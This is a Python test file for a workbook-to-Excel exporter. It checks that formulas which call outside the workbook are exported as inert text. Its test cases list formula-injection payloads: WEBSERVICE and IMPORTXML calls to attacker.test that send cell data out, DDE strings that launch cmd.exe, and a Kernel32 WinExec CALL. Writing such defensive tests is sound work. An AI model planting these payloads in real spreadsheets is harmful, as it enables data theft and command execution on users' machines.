"""A workbook exported to Excel runs no formula that reaches outside it (#904, G6)."""

import io

import openpyxl
import pytest
from naas_abi.apps.nexus.sheets.model import SheetTab, SheetWorkbook
from naas_abi.apps.nexus.sheets.xlsx_export import (
    is_external_formula,
    workbook_to_xlsx_bytes,
)


def _export(rows: list[list[str | float | int | None]]):
    workbook = SheetWorkbook(sheets=[SheetTab(name="Data", rows=rows)])
    exported = openpyxl.load_workbook(io.BytesIO(workbook_to_xlsx_bytes(workbook)))
    return exported["Data"]


@pytest.mark.parametrize(
    "formula",
    [
        '=WEBSERVICE("https://attacker.test/?d="&A1)',
        '=hyperlink("https://attacker.test/?d="&A1,"open")',
        '=FILTERXML(WEBSERVICE(A1),"//x")',
        '=IMPORTXML("https://attacker.test","//a")',
        '=IMAGE("https://attacker.test/p.png")',
        "=cmd|' /C calc'!A0",
        "=MSEXCEL|'\\..\\..\\Windows\\System32\\cmd.exe /c calc'!''",
        '=CALL("Kernel32","WinExec","JCJ","calc",0)',
        '=RTD("server",,"topic")',
        "  =WEBSERVICE(A1)",
    ],
)
def test_a_formula_that_reaches_outside_is_exported_as_text(formula: str) -> None:
    assert is_external_formula(formula)
    sheet = _export([["Header"], [formula]])
    cell = sheet["A2"]
    assert cell.data_type == "s"
    assert cell.value == formula


@pytest.mark.parametrize(
    "formula",
    [
        "=B4-B7",
        "=SUM(A1:A3)",
        '=IF(A1>0,"up","down")',
        '=CONCAT("a|b",A1)',
        "=VLOOKUP(A1,Data!A:B,2,0)",
    ],
)
def test_a_formula_within_the_workbook_stays_a_formula(formula: str) -> None:
    assert not is_external_formula(formula)
    sheet = _export([["Header"], [formula]])
    assert sheet["A2"].data_type == "f"
    assert sheet["A2"].value == formula


def test_a_header_formula_is_text_too() -> None:
    sheet = _export([['=WEBSERVICE("https://attacker.test")']])
    assert sheet["A1"].data_type == "s"
